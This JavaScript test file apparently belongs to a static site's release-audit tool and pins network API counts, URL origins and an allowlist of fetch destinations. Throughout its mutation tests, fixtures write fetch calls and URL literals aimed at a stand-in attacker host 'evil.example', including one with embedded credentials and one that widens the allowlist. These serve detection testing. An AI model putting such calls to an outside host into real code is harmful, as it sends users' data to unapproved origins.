"use strict";
/* A120 network-surface audit — pins + mutation tests
 * for the release-gate check in tools/release-audit.js
 * (network-surface, rules in
 * tools/network-surface-audit.js).
 *
 * Coverage checked first, not duplicated blindly: A49
 * owns sinks/CSP, A37 pins connect-src per page, A86
 * external anchors, A110/A116 script/font origins,
 * A112 JS syntax/module graph, A118 storage keys. None
 * inventoried network APIs or URL literals in shipped
 * JS. A120 owns that: per-module API-kind, call-site
 * target-class, and per-origin literal pins, with the
 * six native-browsing allowlisted origins as the only
 * legitimate external fetch destinations.
 *
 * Real tree (3612fb8): 63 JS files (53 hand-written,
 * 10 compiled), 14 inline scripts, 6 modules with an
 * API surface, 13 with URL literals, API sites 15,
 * targets same-origin 5 / dynamic 2 / other 0, URL
 * literals 95 (allowlisted 13, other 65, pattern 8,
 * scheme 9), 21 distinct origins; clean, empty
 * known-legacy set, zero site/ bytes changed.
 *
 * Mutations run on temp fixture trees only; the real
 * site/ is never mutated. Findings must carry path +
 * rule + counts only — URLs and origins never echoed.
 *
 * Limits: static only; nothing is fetched, runtime
 * network behaviour is unproven. Same-model tests are
 * not independent verification. Rating stays 3.8/5. */
const test = require("node:test");
const assert = require("node:assert/strict");
const { spawnSync } = require("node:child_process");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");

const ROOT = path.join(__dirname, "..");
const { audit } = require(path.join(ROOT, "tools/release-audit.js"));
const net = require(
  path.join(ROOT, "tools/network-surface-audit.js"));

function fixtureTree(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "avx-a120-"));
  const all = {
    "site/app.js": "\"use strict\";\nvar x = 1;\n",
    ...files,
  };
  for (const [rel, content] of Object.entries(all)) {
    if (content === null) continue;
    const full = path.join(dir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content);
  }
  return dir;
}
function auditFixture(files) {
  const dir = fixtureTree(files);
  try { return net.auditTree(dir); }
  finally { fs.rmSync(dir, { recursive: true, force: true }); }
}
const details = (result) =>
  result.findings.map((f) => f.path + " " + f.detail);
function expectRule(result, rule, count = 1, atPath) {
  assert.equal(result.ok, false,
    "expected failure for " + rule);
  assert.ok(details(result).some((d) =>
    d.includes("network-surface/" + rule + ": " + count +
      " occurrence(s)") &&
    (atPath === undefined || d.startsWith(atPath + " "))),
    rule + ": " + count + " in " +
    JSON.stringify(details(result)));
}
function expectNoRule(result, rule) {
  assert.ok(!details(result).some((d) =>
    d.includes("network-surface/" + rule + ":")),
    "unexpected " + rule + " in " +
    JSON.stringify(details(result)));
}
function expectClean(result) {
  assert.deepEqual(result.findings, [],
    "expected clean: " + JSON.stringify(details(result)));
  assert.equal(result.ok, true);
}

test("A120 real tree: network surface pinned, clean", () => {
  const result = audit(ROOT);
  assert.equal(result.ok, true,
    "release gate must pass; findings: " +
    JSON.stringify(result.findings));
  const s = result.summary;
  assert.equal(s.netJsFiles, 63);
  assert.equal(s.netHandWrittenFiles, 53);
  assert.equal(s.netCompiledFiles, 10);
  assert.equal(s.netInlineScripts, 14);
  assert.equal(s.netModulesWithApi, 6);
  assert.equal(s.netModulesWithUrlLiterals, 13);
  assert.equal(s.netApiSites, 15);
  assert.equal(s.netFetchCall, 4);
  assert.equal(s.netFetchMember, 2);
  assert.equal(s.netFetchRef, 1);
  assert.equal(s.netXhr, 0);
  assert.equal(s.netXhrOpen, 0);
  assert.equal(s.netWebSocket, 0);
  assert.equal(s.netEventSource, 0);
  assert.equal(s.netSendBeacon, 0);
  assert.equal(s.netImportScripts, 0);
  assert.equal(s.netWorker, 0);
  assert.equal(s.netRequest, 0);
  assert.equal(s.netRtc, 0);
  assert.equal(s.netWebTransport, 0);
  assert.equal(s.netSwRegister, 3);
  assert.equal(s.netServiceWorkerRef, 5);
  assert.equal(s.netTargetSameOrigin, 5);
  assert.equal(s.netTargetAllowlisted, 0);
  assert.equal(s.netTargetOther, 0);
  assert.equal(s.netTargetScheme, 0);
  assert.equal(s.netTargetDynamic, 2);
  assert.equal(s.netUrlLiterals, 95);
  assert.equal(s.netLiteralSameOrigin, 0);
  assert.equal(s.netLiteralAllowlisted, 13);
  assert.equal(s.netLiteralOther, 65);
  assert.equal(s.netDistinctOrigins, 21);
  assert.equal(s.netDistinctAllowlistedOrigins, 6);
  assert.equal(s.netDistinctOtherOrigins, 15);
  assert.equal(s.netPatternLiterals, 8);
  assert.equal(s.netSchemeLiterals, 9);
  assert.equal(s.netApiStrings, 6);
  assert.equal(s.netCredentialUrls, 0);
  assert.equal(s.netAllowlistOrigins, 6);
  assert.equal(s.netKnownLegacy, 0);
  assert.equal(Object.keys(net.PINNED_MODULES).length, 16);
  assert.equal(net.COMPILED_BUNDLES.size, 10);
  assert.equal(net.ALLOWLISTED_ORIGINS.size, 6);
  assert.deepEqual(net.KNOWN_LEGACY, {});
  assert.equal(net.RULES.length, 11);
  assert.equal(new Set(net.RULES).size, 11);
  /* Pin totals match the measured tree exactly, so
   * shrinkage fails here and forces a deliberate
   * re-pin (the A92/A118 shape). */
  const pins = Object.values(net.PINNED_MODULES);
  const sum = (pick) => pins.reduce(
    (a, p) => a + Object.values(pick(p) || {})
      .reduce((x, y) => x + y, 0), 0);
  assert.equal(sum((p) => p.api), 15);
  assert.equal(sum((p) => p.targets), 7);
  assert.equal(sum((p) => p.origins), 78);
  assert.equal(sum((p) => p.patterns), 8);
  assert.equal(sum((p) => p.schemes), 9);
  assert.equal(pins.reduce(
    (a, p) => a + (p.apiStrings || 0), 0), 6);
  /* Every allowlisted origin is pinned in
   * native-browsing (source + allowlist literals). */
  const nb = net.PINNED_MODULES["assets/native-browsing.js"];
  for (const origin of net.ALLOWLISTED_ORIGINS)
    assert.ok(nb.origins[origin] >= 2, origin);
});

test("A120 URL classification", () => {
  const cls = (v) => net.classifyUrl(v).cls;
  assert.equal(cls("https://tjforstner-web.github.io/x"),
    "same-origin");
  assert.equal(cls("https://hn.algolia.com/api"),
    "allowlisted");
  assert.equal(cls("https://en.wikipedia.org/wiki/X"),
    "allowlisted");
  assert.equal(cls("https://x.com/ApexVoidX"), "other");
  assert.equal(cls("http://hn.algolia.com/api"), "other",
    "http downgrade of an allowlisted host is other");
  assert.equal(cls("//evil.example/x"), "other");
  assert.equal(cls("//hn.algolia.com/x"), "allowlisted");
  assert.equal(cls("//"), "pattern");
  assert.equal(cls("//[redacted]@"), "pattern");
  assert.equal(cls("https://"), "pattern");
  assert.equal(cls("data:text/plain,x"), "scheme");
  assert.equal(cls("javascript:void(0)"), "scheme");
  assert.equal(cls("apexvoidx://task/"), "scheme");
  assert.equal(cls("../data/signals.json"), "relative");
  assert.equal(cls("/oddity-console/sw.js"), "relative");
  assert.equal(
    net.classifyUrl("https://user:secret@evil.example/")
      .credential, true);
  assert.equal(
    net.classifyTemplatePrefix("https://solscan.io/token/")
      .cls, "other");
  assert.equal(
    net.classifyTemplatePrefix("https://").cls, "pattern");
  assert.equal(net.classifyTemplatePrefix("data/"), null);
});

test("A120 pinned legitimate surface stays clean", () => {
  /* Same-origin data fetch in its pinned module. */
  expectClean(auditFixture({
    "site/assets/intelligence.js":
      "fetch(\"../data/intelligence-signals.json\");\n",
  }));
  expectClean(auditFixture({
    "site/assets/console.js":
      "fetch(new URL(\"data/status-log.json\", " +
      "document.baseURI));\n" +
      "var link = \"https://x.com/ApexVoidX\";\n",
  }));
  /* Service-worker registration, pinned registrars. */
  expectClean(auditFixture({
    "site/assets/sw-register.js":
      "if (\"serviceWorker\" in navigator) " +
      "navigator.serviceWorker.register(\"sw.js\");\n",
  }));
  /* Native browsing: exact allowlist array, one source
   * literal, dynamic fetch target, two registrations. */
  const allowlist = [...net.ALLOWLISTED_ORIGINS]
    .map((o) => "\"" + o + "\"").join(", ");
  expectClean(auditFixture({
    "site/assets/native-browsing.js":
      "var POLICY = { allowedOrigins: [" + allowlist +
      "] };\n" +
      "var SOURCES = [{ url: " +
      "\"https://hn.algolia.com/api/v1/search\" }];\n" +
      "function go(u, o) { return fetch(u, o); }\n" +
      "if (\"serviceWorker\" in navigator) " +
      "navigator.serviceWorker.register(\"../sw.js\");\n" +
      "if (\"serviceWorker\" in navigator) " +
      "navigator.serviceWorker.register(\"../sw.js\");\n",
  }));
  /* SW fetch-handler passthrough + fetch-event string. */
  expectClean(auditFixture({
    "site/sw.js":
      "self.addEventListener(\"fetch\", function (e) {\n" +
      "  e.respondWith(fetch(e.request));\n});\n",
  }));
  /* Compiled bundle below its ceiling. */
  expectClean(auditFixture({
    "site/assets/index-sRGY22oi.js":
      "var a = r.fetch, b = fetch;\n" +
      "var ns = \"http://www.w3.org/2000/svg\";\n",
  }));
  /* Object keys and declarations are not API uses. */
  expectClean(auditFixture({
    "site/app.js":
      "var o = { fetch: 1, WebSocket: 2 };\n" +
      "function fetch() { return 1; }\n",
  }));
});

test("A120 new network surface fails closed", () => {
  const cases = [
    ["fetch(\"/data.json\");\n", 1],
    ["window.fetch(\"/data.json\");\n", 1],
    ["var r = new XMLHttpRequest();\n" +
      "r.open(\"GET\", \"/x\");\n", 2],
    ["var w = new WebSocket(\"/ws\");\n", 1],
    ["var e = new EventSource(\"/events\");\n", 1],
    ["navigator.sendBeacon(\"/collect\", \"x\");\n", 1],
    ["importScripts(\"/extra.js\");\n", 1],
    ["var w = new Worker(\"/worker.js\");\n", 1],
    ["var r = new Request(\"/x\");\n", 1],
    ["navigator.serviceWorker.register(\"/sw.js\");\n", 2],
  ];
  for (const [src, count] of cases) {
    const result = auditFixture({ "site/app.js": src });
    expectRule(result, "new-network-surface", count,
      "site/app.js");
  }
  /* Inline script on a page with no pin. */
  const inline = auditFixture({
    "site/index.html":
      "<!DOCTYPE html><html><body><script>" +
      "fetch(\"/data.json\");" +
      "</script></body></html>\n",
  });
  expectRule(inline, "new-network-surface", 1,
    "site/index.html");
  /* A rebuilt bundle under a new hashed name is
   * hand-written until pinned. */
  expectRule(auditFixture({
    "site/assets/index-AAAAAAAA.js":
      "fetch(\"/data.json\");\n",
  }), "new-network-surface", 1,
    "site/assets/index-AAAAAAAA.js");
});

test("A120 API and target growth in pinned modules", () => {
  const growth = auditFixture({
    "site/assets/console.js":
      "fetch(\"data/a.json\");\nfetch(\"data/b.json\");\n",
  });
  expectRule(growth, "network-api-growth", 1,
    "site/assets/console.js");
  expectRule(growth, "target-class-growth", 1,
    "site/assets/console.js");
  expectNoRule(growth, "new-network-surface");

  const compiled = auditFixture({
    "site/assets/index-sRGY22oi.js":
      "var a = r.fetch, b = s.fetch, c = t.fetch;\n",
  });
  expectRule(compiled, "network-api-growth", 1,
    "site/assets/index-sRGY22oi.js");

  /* Dynamic target where only same-origin is pinned. */
  const dynamic = auditFixture({
    "site/assets/intelligence.js": "fetch(u);\n",
  });
  expectRule(dynamic, "dynamic-target-unpinned", 1,
    "site/assets/intelligence.js");
  expectNoRule(dynamic, "network-api-growth");

  /* Same-origin target growth with API count pinned:
   * native-browsing fetch turns literal. */
  const sameGrowth = auditFixture({
    "site/assets/native-browsing.js":
      "fetch(\"../data/x.json\");\n" +
      "navigator.serviceWorker.register(\"../sw.js\");\n" +
      "navigator.serviceWorker.register(\"../sw.js\");\n",
  });
  expectRule(sameGrowth, "target-class-growth", 1,
    "site/assets/native-browsing.js");
});

test("A120 call-site targets: other and allowlisted", () => {
  /* Fetching a non-allowlisted origin, even one whose
   * literals are pinned as links in that module. */
  const pinnedLink = auditFixture({
    "site/assets/console.js":
      "fetch(\"https://x.com/api\");\n",
  });
  expectRule(pinnedLink, "target-other-origin", 1,
    "site/assets/console.js");
  expectNoRule(pinnedLink, "unpinned-url-origin");

  /* Binding, concat, template, and protocol-relative
   * targets all resolve to their origin class. */
  for (const src of [
    "var u = \"https://evil.example/x\";\nfetch(u);\n",
    "fetch(\"https://evil.example/\" + name);\n",
    "fetch(`https://evil.example/${name}`);\n",
    "fetch(\"//evil.example/x\");\n",
    "fetch(\"data:text/plain,secret-marker\");\n",
  ]) {
    const result = auditFixture({
      "site/assets/intelligence.js": src,
    });
    expectRule(result, "target-other-origin", 1,
      "site/assets/intelligence.js");
    assert.ok(!JSON.stringify(result.findings)
      .includes("evil.example"),
      "origin must never be echoed");
    assert.ok(!JSON.stringify(result.findings)
      .includes("secret-marker"),
      "URL must never be echoed");
  }

  /* Allowlisted literal target: the legitimate path is
   * the dynamic, runtime-checked one, so a literal
   * allowlisted fetch is unpinned even in
   * native-browsing. */
  const allowlisted = auditFixture({
    "site/assets/native-browsing.js":
      "fetch(\"https://hn.algolia.com/api/v1/search\");\n",
  });
  expectRule(allowlisted, "target-allowlisted-unpinned", 1,
    "site/assets/native-browsing.js");
  expectNoRule(allowlisted, "target-other-origin");
  expectNoRule(allowlisted, "unpinned-url-origin");
});

test("A120 URL literal inventory pins", () => {
  const unpinned = auditFixture({
    "site/app.js":
      "var u = \"https://evil.example/secret-marker\";\n",
  });
  expectRule(unpinned, "unpinned-url-origin", 1,
    "site/app.js");
  assert.ok(!JSON.stringify(unpinned.findings)
    .includes("evil.example"));
  assert.ok(!JSON.stringify(unpinned.findings)
    .includes("secret-marker"));

  /* Origin swap at the same count is still a finding:
   * pins are per origin, not per class. */
  const swap = auditFixture({
    "site/assets/console.js":
      "var u = \"https://evil.example/\";\n",
  });
  expectRule(swap, "unpinned-url-origin", 1,
    "site/assets/console.js");

  /* Growth in a pinned origin / pattern / scheme. */
  expectRule(auditFixture({
    "site/assets/console.js":
      "var a = \"https://x.com/1\";\n" +
      "var b = \"https://x.com/2\";\n",
  }), "url-literal-growth", 1, "site/assets/console.js");
  expectRule(auditFixture({
    "site/assets/evidence-foundation.js":
      "var a = \"https://\" + h;\n" +
      "var b = \"https://\" + h;\n",
  }), "url-literal-growth", 1,
    "site/assets/evidence-foundation.js");
  expectRule(auditFixture({
    "site/assets/index-sRGY22oi.js":
      "var a = \"javascript:1\";\n" +
      "var b = \"javascript:2\";\n" +
      "var c = \"javascript:3\";\n",
  }), "url-literal-growth", 1,
    "site/assets/index-sRGY22oi.js");

  /* Protocol-relative and template-prefix literals. */
  expectRule(auditFixture({
    "site/app.js": "var u = \"//evil.example/x\";\n",
  }), "unpinned-url-origin", 1, "site/app.js");
  expectRule(auditFixture({
    "site/app.js": "var u = `https://evil.example/${x}`;\n",
  }), "unpinned-url-origin", 1, "site/app.js");

  /* Credential-bearing URL: finding, never echoed. */
  const credential = auditFixture({
    "site/app.js":
      "var u = \"https://user:secret-marker@evil.example/\";\n",
  });
  expectRule(credential, "credential-url", 1, "site/app.js");
  assert.ok(!JSON.stringify(credential.findings)
    .includes("secret-marker"));
});

test("A120 obfuscation and allowlist drift", () => {
  const obfuscated = auditFixture({
    "site/app.js": "window[\"fetch\"](\"/data.json\");\n",
  });
  expectRule(obfuscated, "obfuscated-network-access", 1,
    "site/app.js");
  expectNoRule(obfuscated, "new-network-surface");

  expectRule(auditFixture({
    "site/sw.js":
      "self.addEventListener(\"fetch\", f);\n" +
      "self.addEventListener(\"fetch\", g);\n",
  }), "obfuscated-network-access", 1, "site/sw.js");

  const origins = [...net.ALLOWLISTED_ORIGINS];
  const list = (arr) =>
    arr.map((o) => "\"" + o + "\"").join(", ");
  /* One origin removed from the allowlist. */
  expectRule(auditFixture({
    "site/assets/native-browsing.js":
      "var POLICY = { allowedOrigins: [" +
      list(origins.slice(1)) + "] };\n",
  }), "allowlist-drift", 1,
    "site/assets/native-browsing.js");
  /* One origin added (also an unpinned literal). */
  const widened = auditFixture({
    "site/assets/native-browsing.js":
      "var POLICY = { allowedOrigins: [" +
      list([...origins, "https://evil.example"]) +
      "] };\n",
  });
  expectRule(widened, "allowlist-drift", 1,
    "site/assets/native-browsing.js");
  expectRule(widened, "unpinned-url-origin", 1,
    "site/assets/native-browsing.js");
  /* Duplicate entry. */
  expectRule(auditFixture({
    "site/assets/native-browsing.js":
      "var POLICY = { allowedOrigins: [" +
      list([...origins, origins[0]]) + "] };\n",
  }), "allowlist-drift", 1,
    "site/assets/native-browsing.js");
});

test("A120 inventory and known-legacy contract", () => {
  const empty = auditFixture({ "site/app.js": null });
  assert.equal(empty.ok, false);
  assert.ok(details(empty).some((d) =>
    d.includes("network-surface/inventory:")),
    details(empty));

  net.KNOWN_LEGACY["site/pinned.js"] =
    { "unpinned-url-origin": 2 };
  try {
    const exact = net.applyKnownLegacy("site/pinned.js",
      [{ rule: "unpinned-url-origin", count: 2 }]);
    assert.deepEqual(exact.findings, []);
    assert.equal(exact.knownLegacy, 2);
    const shrunk = net.applyKnownLegacy("site/pinned.js",
      [{ rule: "unpinned-url-origin", count: 1 }]);
    assert.equal(shrunk.findings.length, 1);
    assert.equal(shrunk.findings[0].pinned, 2);
    const fixed = net.applyKnownLegacy("site/pinned.js", []);
    assert.equal(fixed.findings.length, 1);
    assert.equal(fixed.findings[0].count, 0);
  } finally {
    delete net.KNOWN_LEGACY["site/pinned.js"];
  }
});

test("A120 standalone CLI", () => {
  const tool = path.join(ROOT, "tools/network-surface-audit.js");
  const ok = spawnSync(process.execPath, [tool],
    { encoding: "utf8" });
  assert.equal(ok.status, 0, ok.stdout + ok.stderr);
  assert.match(ok.stdout, /network-surface-audit: PASS/);
  assert.match(ok.stdout, /distinct origins 21/);
  const json = spawnSync(process.execPath, [tool, "--json"],
    { encoding: "utf8" });
  assert.equal(json.status, 0, json.stdout + json.stderr);
  assert.equal(JSON.parse(json.stdout).ok, true);
  const bad = spawnSync(process.execPath, [tool, "--nope"],
    { encoding: "utf8" });
  assert.equal(bad.status, 2);
  const dir = fixtureTree({
    "site/app.js":
      "fetch(\"https://evil.example/secret-marker\");\n",
  });
  try {
    const fail = spawnSync(process.execPath,
      [tool, "--root", dir], { encoding: "utf8" });
    assert.equal(fail.status, 1, fail.stdout + fail.stderr);
    assert.match(fail.stdout, /network-surface-audit: FAIL/);
    assert.ok(!fail.stdout.includes("evil.example"),
      fail.stdout);
    assert.ok(!fail.stdout.includes("secret-marker"),
      fail.stdout);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
